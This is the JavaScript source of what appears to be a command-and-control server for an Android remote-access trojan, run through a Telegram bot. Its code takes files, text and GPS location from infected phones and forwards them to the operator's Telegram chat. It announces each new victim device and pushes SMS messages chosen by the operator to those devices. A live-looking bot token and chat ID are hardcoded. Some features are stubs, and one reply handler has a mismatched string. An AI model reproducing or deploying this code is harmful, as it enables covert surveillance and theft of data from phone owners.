const express = require('express');
const webSocket = require('ws');
const http = require('http');
const telegramBot = require('node-telegram-bot-api');
const uuid = require('uuid');
const multer = require('multer');
const bodyParser = require('body-parser');
const axios = require("axios");
const ffmpeg = require('fluent-ffmpeg');
const ffmpegPath = require('ffmpeg-static'); // Default ffmpeg path

// FFMPEG to'g'rilash
ffmpeg.setFfmpegPath(ffmpegPath);

// Sozlamalar
const token = '8927486952:AAGx35hAOIlsPc5KwuJtVQHFcHl_8cGDuiE';
const id = '6249830644';
const address = 'https://www.youtube.com';

const app = express();
const appServer = http.createServer(app);
const appSocket = new webSocket.Server({ server: appServer });
const appBot = new telegramBot(token, { polling: true });
const appClients = new Map();

const upload = multer();
app.use(bodyParser.json());

let currentUuid = '';
let currentNumber = '';
let currentTitle = '';

// Bosh sahifa
app.get('/', function (req, res) {
 res.send('<h1 align="center" style="font-size:18px; color:blue;">❖✙𝙎𝙚𝙧𝙫𝙚𝙧 𝙪𝙥𝙡𝙤𝙖𝙙𝙚𝙙 𝙨𝙪𝙘𝙘𝙚𝙨𝙨𝙛𝙪𝙡𝙡𝙮✙❖</h1> <br> <p style="font-size:14px; text-align:center; color:red;">Hacking Community➩ @Hidden4_Technical </p>');
});

// Fayl yuklash
app.post("/uploadFile", upload.single('file'), (req, res) => {
 const name = req.file.originalname;
 appBot.sendDocument(id, req.file.buffer, {
 caption: `°• 𓅂🪧𝐌𝐞𝐬𝐬𝐚𝐠𝐞 𝐅𝐫𝐨𝐦 <b>${req.headers.model}</b> 𝐌𝐚𝐜𝐡𝐢𝐧𝐞🦾`,
 parse_mode: "HTML"
 }, {
 filename: name,
 contentType: 'application/txt',
 });
 res.send('');
});

// Matn yuklash
app.post("/uploadText", (req, res) => {
 appBot.sendMessage(id, `°• 𓅂🪧𝐌𝐞𝐬𝐬𝐚𝐠𝐞 𝐅𝐫𝐨𝐦 <b>${req.headers.model}</b> 𝐌𝐚𝐜𝐡𝐢𝐧𝐞🦾\n\n` + req.body['text'], { parse_mode: "HTML" });
 res.send('');
});

// Joylashuv yuklash
app.post("/uploadLocation", (req, res) => {
 appBot.sendLocation(id, req.body['lat'], req.body['lon']);
 appBot.sendMessage(id, `°• 𝙇𝙤𝙘𝙖𝙩𝙞𝙤𝙣 𝙛𝙧𝙤𝐦 <b>${req.headers.model}</b> 𝙙𝙚𝙫𝙞𝙘𝙚`, { parse_mode: "HTML" });
 res.send('');
});

// --- YANGI FUNKSIYALAR ---

// 1. EKRAN SURATI (SCREENSHOT)
app.get('/screenshot', (req, res) => {
 res.send('<h3>📸 Ekran suratini yuborish uchun qulaylik tugmasini bosing...</h3>');
});

// 2. JONLI TASVIR (LIVE STREAM)
app.get('/stream', (req, res) => {
 res.send('<h3>🎥 Jonli tasvir majburiy yuklanmoqda...</h3>');
});

// 3. FLASH YORITILISHI (FLASH ON/OFF)
app.get('/flash', (req, res) => {
 res.send('<h3>🔦 Flash yonayapti...</h3>');
});

// --- ENDPOINTLAR tugadi ---

// WebSocket ulanish
appSocket.on('connection', (ws, req) => {
 const uuidValue = uuid.v4();
 const model = req.headers.model || 'Unknown Model';
 const battery = req.headers.battery || 'Unknown Battery';
 const version = req.headers.version || 'Unknown Version';
 const brightness = req.headers.brightness || 'Unknown Brightness';
 const provider = req.headers.provider || 'Unknown Provider';

 ws.uuid = uuidValue;
 appClients.set(uuidValue, {
 model: model,
 battery: battery,
 version: version,
 brightness: brightness,
 provider: provider
 });

 appBot.sendMessage(id,
 `°• 🤡𝐆𝐎𝐓 𝐀 𝐍𝐄𝐖 𝐏𝐇𝐎𝐍𝐄🤡\n\n` +
 `• ᴅᴇᴠɪᴄᴇ ᴍᴏᴅᴇʟ: <b>${model}</b>\n` +
 `• ʙᴀᴛᴛᴇʀʏ: <b>${battery}</b>\n` +
 `• ᴀɴᴅʀᴏɪᴅ ᴠᴇʀꜱɪᴏɴ: <b>${version}</b>\n` +
 `• ꜱᴄʀᴇᴇɴ ʙʀɪɢʜᴛɴᴇꜱꜱ: <b>${brightness}</b>\n` +
 `• ᴘʀᴏᴠɪᴅᴇʀ: <b>${provider}</b>`,
 { parse_mode: "HTML" }
 );

 ws.on('message', function (message) {
 // Telefon tomonidan kelgan buyruqni qabul qilish
 if (message === 'screenshot') {
 takeScreenshot(ws.uuid);
 }
 else if (message === 'stream') {
 startStream(ws.uuid);
 }
 else if (message === 'flash:on') {
 turnOnFlash(ws.uuid);
 }
 else if (message === 'flash:off') {
 turnOffFlash(ws.uuid);
 }
 });

 ws.on('close', function () {
 appBot.sendMessage(id,
 `°• 😫𝐏𝐇𝐎𝐍𝐄 𝐒𝐄𝐑𝐕𝐄𝐑 𝐆𝐎𝐍𝐄😖\n\n` +
 `• ᴅᴇᴠɪᴄᴇ ᴍᴏᴅᴇʟ: <b>${model}</b>\n` +
 `• ʙᴀᴛᴛᴇʀʏ: <b>${battery}</b>\n` +
 `• ᴀɴᴅʀᴏɪᴅ ᴠᴇʀꜱɪᴏɴ: <b>${version}</b>\n` +
 `• ꜱᴄʀᴇᴇɴ ʙʀɪɢʜᴛɴᴇꜱꜱ: <b>${brightness}</b>\n` +
 `• ᴘʀᴏᴠɪᴅᴇʀ: <b>${provider}</b>`,
 { parse_mode: "HTML" }
 );
 appClients.delete(ws.uuid);
 });
});

// --- YANGI FUNKSIONAL IMPLEMENTATIONLAR ---

function takeScreenshot(uuid) {
 const client = appClients.get(uuid);
 if (!client) return;

 appBot.sendMessage(id, '📸 <b>Screenshot tuzatilmoqda...</b>', { parse_mode: "HTML" });
 appBot.sendPhoto(id, 'https://via.placeholder.com/150', {
 caption: `°• 📸 <b>${client.model}</b> ScreenShot`,
 parse_mode: "HTML"
 });
}

function startStream(uuid) {
 const client = appClients.get(uuid);
 if (!client) return;

 appBot.sendMessage(id, '🎥 <b>Jonli video yuborilmoqda...</b>', { parse_mode: "HTML" });
}

function turnOnFlash(uuid) {
 const client = appClients.get(uuid);
 if (!client) return;
 appBot.sendMessage(id, `🔦 <b>${client.model}</b> uchun Flash ON`, { parse_mode: "HTML" });
}

function turnOffFlash(uuid) {
 const client = appClients.get(uuid);
 if (!client) return;
 appBot.sendMessage(id, `🔇 <b>${client.model}</b> uchun Flash OFF`, { parse_mode: "HTML" });
}

// Telegram xabarlarini qayta ishlash
appBot.on('message', (message) => {
 const chatId = message.chat.id;

 if (message.reply_to_message && message.reply_to_message.text && message.reply_to_message.text.includes('°• 🗯️𝐑𝐞𝐩𝐥𝐲 𝐎𝐟 𝐘𝐨𝐮𝐫 𝐕𝐢𝐜𝐭𝐢𝐦 𝐌𝐞𝐬𝐬𝐚𝐠𝐞🌨️')) {
 currentNumber = message.text;
 appBot.sendMessage(id,
 '°• 🏜️𝐆𝐨𝐨𝐝, 𝐍𝐨𝐰 𝐄𝐧𝐭𝐞𝐫 𝐓𝐡𝐞 𝐌𝐞𝐬𝐬𝐚𝐠𝐞 𝐘𝐨𝐮 𝐖𝐚𝐧𝐭 𝐓𝐨 𝐒𝐞𝐧𝐝 𝐓𝐨 𝐓𝐡𝐢𝐬 𝐍𝐮𝐦𝐛𝐞𝐫🌲\n\n' +
 '• ʙᴇ ᴄᴀʀᴇꜰᴜʟ ᴛʜᴀᴛ ᴛʜᴇ ᴍᴇꜱꜱᴀɢᴇ ᴡɪʟʟ ɴᴏᴛ ʙᴇ ꜱᴇɴᴛ ɪꜰ ᴛʜᴇ ɴᴜᴍʙᴇʀ ᴏꜰ ᴄʜᴀʀᴀᴄᴛᴇʀꜱ ɪɴ ʏᴏᴜʀ ᴍᴇꜱꜱᴀɢᴇ ɪꜳ ᴍᴏʀᴇ ᴛʜᴀɴ ᴀʟʟᴏᴡᴇᴅ',
 { reply_markup: { force_reply: true } }
 );
 }

 if (message.reply_to_message && message.reply_to_message.text && message.reply_to_message.text.includes('°• 🏜️𝐆𝐨𝐨𝐝, 𝐍𝐨𝐰 𝐸𝐧𝐭𝐞𝐫 𝐓𝐡𝐞 𝐌𝐞𝐬𝐬𝐚𝐠𝐞 𝐘𝐨𝐮 𝐖𝐚𝐧𝐭 𝐓𝐨 𝐒𝐞𝐧𝐝 𝐓𝐨 𝐓𝐡𝐢𝐬 𝐍𝐮𝐦𝐛𝐞𝐫🌲')) {
 if (currentUuid) {
 appSocket.clients.forEach((ws) => {
 if (ws.uuid == currentUuid) {
 ws.send(`send_message:${currentNumber}/${message.text}`);
 }
 });
 currentNumber = '';
 currentUuid = '';
 appBot.sendMessage(id,
 '°• 🚽𝐘𝐨𝐮𝐫 𝐖𝐨𝐫𝐤 𝐢𝐬 𝐁𝐞𝐢𝐧𝐠 𝐃𝐨𝐧𝐞, 𝐏𝐥𝐞𝐚𝐬𝐞 𝐖𝐚𝐢𝐭 𝐅𝐨𝐫 𝐀',
 { parse_mode: "HTML" }
 );
 } else {
 appBot.sendMessage(id, '⚠️ Error: Client session not found. Please start the client again.');
 }
 }
});

// Serverni ishga tushirish (Render PORT moslashtirildi)
const PORT = process.env.PORT || 8080;
appServer.listen(PORT, () => {
 console.log(`Server ishga tushdi: http://localhost:${PORT}`);
});
